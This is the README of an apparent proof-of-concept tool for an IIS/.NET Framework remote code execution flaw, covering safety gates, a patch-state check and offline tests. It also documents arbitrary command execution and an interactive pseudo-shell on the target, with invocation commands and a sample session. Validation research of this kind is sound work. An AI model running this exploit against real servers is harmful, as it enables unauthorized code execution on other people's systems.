# NemesIIS validator and lab PoC

> ⚠️ **This tool is for authorized security testing and research only.**
> Unauthorized access to computer systems is illegal. Use it only on systems
> you own or have explicit written permission to test.

This repository contains a deliberately bounded proof of concept for
CVE-2026-142748, also known as NemesIIS. It sends a single crafted HTTP request
at a time to one explicit IIS target and requires execution evidence in the
response before reporting confirmation.

The default `dual` mode performs no process creation. Injected VB returns a
fresh client-generated nonce in both a response header and the exact response
body. An optional `whoami-hostname` mode executes only the literal
`whoami.exe` command and also reads `Environment.MachineName`.

The lab-only `command` mode accepts a caller-supplied command line. That
is arbitrary OS command execution in the IIS application-pool context. Although
the client limits target count and request count, the supplied command can
perform any action permitted to that identity.

> Use this software only on systems you own or are explicitly authorized to
> test. A successful validation still executes injected code in the IIS worker
> process and creates security telemetry.

> `command` mode is an active exploit, not a harmless scanner. Use it only in a
> disposable, isolated lab. Commands and their output can appear in request
> headers, terminal history, IIS/HTTP.sys logs, proxies, WAFs, and EDR telemetry.

Microsoft fixed the vulnerability in the December 8, 2026 .NET Framework
security updates. Patch first; this tool is for controlled validation and
research, not as a substitute for patch-state inventory.

## Repository contents

- `Test-NemesIIS-PoC.py` — single-target remote validator.
- `Test-NemesIIS.ps1` — read-only local `System.Web.dll` patch-state check.
- `tests/test_poc.py` — offline unit tests; no network traffic.

The scripts use only the Python and PowerShell standard environments. No
third-party Python packages are required.

## Safety boundary

The validator intentionally enforces the following limits:

- one explicit target per invocation;
- an affirmative `--confirm-authorized` flag before any connection;
- a second `--confirm-command-execution` flag before live `command` mode;
- no redirect following;
- no credentials in target URLs;
- no user-supplied VB; command strings are delivered in a request header, not
  the URL path, so slashes and backslashes are safe;
- at most eight explicit WinSxS candidates;
- one request per unique candidate, stopping on the first confirmation;
- exactly one component in `command` mode, preventing command retries across a
  candidate list;
- response headers bounded to 64 KiB and total response capture to 1 MiB; and
- offline request inspection through `--dry-run` or `--request-base64`.

The `whoami-hostname` and `command` modes launch a process through
`WScript.Shell.Exec`. They are noisier and higher impact than the marker modes.
The default `dual` mode is the appropriate choice when server-side code
execution is sufficient evidence.

## Requirements

- Python 3.10 or newer for the remote validator.
- Windows PowerShell for the optional local patch-state script.
- An IIS site using classic ASP.NET on .NET Framework. ASP.NET Core is not in
  scope for this vulnerability.

## Inspect a request without sending it

Generate one request for review:

```sh
python3 Test-NemesIIS-PoC.py \
  --dry-run \
  --winsxs-component 'EXACT_COMPONENT_NAME' \
  https://iis-lab.example
```

Or export the exact bytes as Base64 for controlled loopback diagnostics:

```sh
python3 Test-NemesIIS-PoC.py \
  --request-base64 \
  --winsxs-component 'EXACT_COMPONENT_NAME' \
  http://127.0.0.1
```

Neither offline mode opens a network connection.

## Run the default marker validation

When the exact WinSxS component is known:

```sh
python3 Test-NemesIIS-PoC.py \
  --confirm-authorized \
  --show-response \
  --winsxs-component 'EXACT_COMPONENT_NAME' \
  https://iis-lab.example
```

To try the two bounded component names carried by this repository:

```sh
python3 Test-NemesIIS-PoC.py \
  --confirm-authorized \
  --try-known-components \
  https://iis-lab.example
```

The built-in list contains one Windows Server 2022 lab-validated x86 component
and one x86 component published in the Searchlight Cyber write-up. It is not an
exhaustive component catalog. A 404 or an inconclusive result can reflect a
different WinSxS name, patching, request filtering, modern path handling,
application routing, or a proxy—not safety.

An administrator can obtain the exact local candidates with:

```powershell
Get-ChildItem "$env:WINDIR\WinSxS\*_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_*" -Directory |
    Where-Object { Test-Path (Join-Path $_.FullName 'default.aspx') } |
    Select-Object -ExpandProperty Name
```

## Optional lab-only identity demonstration

```sh
python3 Test-NemesIIS-PoC.py \
  --confirm-authorized \
  --signal-mode whoami-hostname \
  --show-response \
  --winsxs-component 'EXACT_COMPONENT_NAME' \
  https://iis-lab.example
```

The expected fixed format is:

```text
HOST:<machine>,ID:<domain\identity>
```

The combined hostname-and-identity payload has offline construction and parser
coverage. The earlier fixed `whoami.exe` form was remotely confirmed in an
isolated Windows Server 2022 lab; do not describe the combined form as remotely
confirmed until it has also been reproduced live.

## Compact caller-supplied command demonstration

```sh
python3 Test-NemesIIS-PoC.py \
  --confirm-authorized \
  --confirm-command-execution \
  --signal-mode command \
  --command 'whoami.exe' \
  --show-response \
  --winsxs-component 'EXACT_COMPONENT_NAME' \
  https://iis-lab.example
```

The response begins with `CMD:<nonce>:`. The command is delivered in a custom
HTTP request header (`X-C`), not in the URL path. This avoids IIS request
filtering on percent-encoded slashes and backslashes, so commands like
`cmd.exe /c dir C:\inetpub\wwwroot` and flag arguments like `whoami /priv`
work directly. Do not pass passwords, tokens, or other secrets: the command
can appear in IIS logs, proxies, WAFs, and EDR telemetry.

Command mode and the interactive shell have been live-validated against an
isolated Windows Server 2022 lab instance.

## Interactive command shell

The `--interactive` flag drops you into a persistent pseudo-shell on the target.
Each line you type is validated, sent as a single HTTP request through the
injection channel, and its captured stdout is printed back. The same safety
gates and per-command checks apply to every iteration.

```sh
python3 Test-NemesIIS-PoC.py \
  --confirm-authorized \
  --confirm-command-execution \
  --signal-mode command \
  --interactive \
  --winsxs-component 'EXACT_COMPONENT_NAME' \
  https://iis-lab.example
```

Example session:

```text
NemesIIS interactive shell
  target  : https://iis-lab.example
  winsxs  : EXACT_COMPONENT_NAME
  timeout : 10.0s

Commands run through cmd.exe /c, so builtins like dir, type, and set work directly.
Type exit to leave.

nemesiis iis-lab.example > whoami
iis apppool\defaultapppool
  0.4s

nemesiis iis-lab.example > hostname
WIN-LAB01
  0.3s

nemesiis iis-lab.example > exit
2 commands executed.
```

Commands typed at the prompt are automatically wrapped in `cmd.exe /c`, so
Windows shell builtins (`dir`, `type`, `set`, `echo`) and shell operators
(`|`, `&`, `>`) work directly. The one-shot `--command` mode does not wrap
and calls executables through `WScript.Shell.Exec` directly.

The interactive mode requires `--signal-mode command` and both confirmation
flags. It cannot be combined with `--dry-run`, `--request-base64`, or an
explicit `--command`.

## Results and exit codes

Success requires an injected value, not merely an HTTP status:

| Exit | Meaning |
| --- | --- |
| `0` | The expected fixed execution signal was confirmed |
| `1` | Inconclusive; no expected signal was observed |
| `2` | Input, TLS, network, or HTTP parsing error |

The default mode accepts either the exact nonce header or the exact decoded
body as confirmation and reports when both are present. The identity mode
requires both a syntactically valid hostname and a Windows-style
`domain\identity` result. Command mode requires the nonce-bound `CMD:` response
prefix; an HTTP status alone is never treated as confirmation.

## Check local patch state

On the Windows host:

```powershell
.\Test-NemesIIS.ps1
```

This is read-only and makes no network request. It checks the discovered
`System.Web.dll` copies against the fixed 4.x builds. The .NET Framework 3.5
fixed build is OS-dependent, so that branch is deliberately reported as
indeterminate rather than risking a false-safe result. Its verdict describes
files on disk; restart affected workers or the server after patching so an old
assembly is not left loaded.

## Offline verification

```sh
python3 -m unittest discover -s tests -v
python3 -m py_compile Test-NemesIIS-PoC.py
```

The tests use synthetic responses and monkey-patched transport functions. They
do not contact a target.

## Research provenance

This implementation was developed from the public Searchlight Cyber technical
write-up and independently reproduced in a personally funded, isolated AWS lab.
It does not claim discovery or priority for the vulnerability or exploit chain.
Other public implementations were reviewed later for comparison; no source code
was copied from them.

## References

- [Microsoft Security Update Guide: CVE-2026-142748](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-142748)
- [Searchlight Cyber: NemesIIS technical write-up](https://www.slcyber.io/research/nemesiis-writeup)
- [VulnCheck: early technical observations](https://www.vulncheck.com/blog/cve-2026-142748-nemesiis)
- [Corelight: open-source network detections](https://github.com/corelight/cve-2026-142748)

## License

Released under the [MIT License](LICENSE).
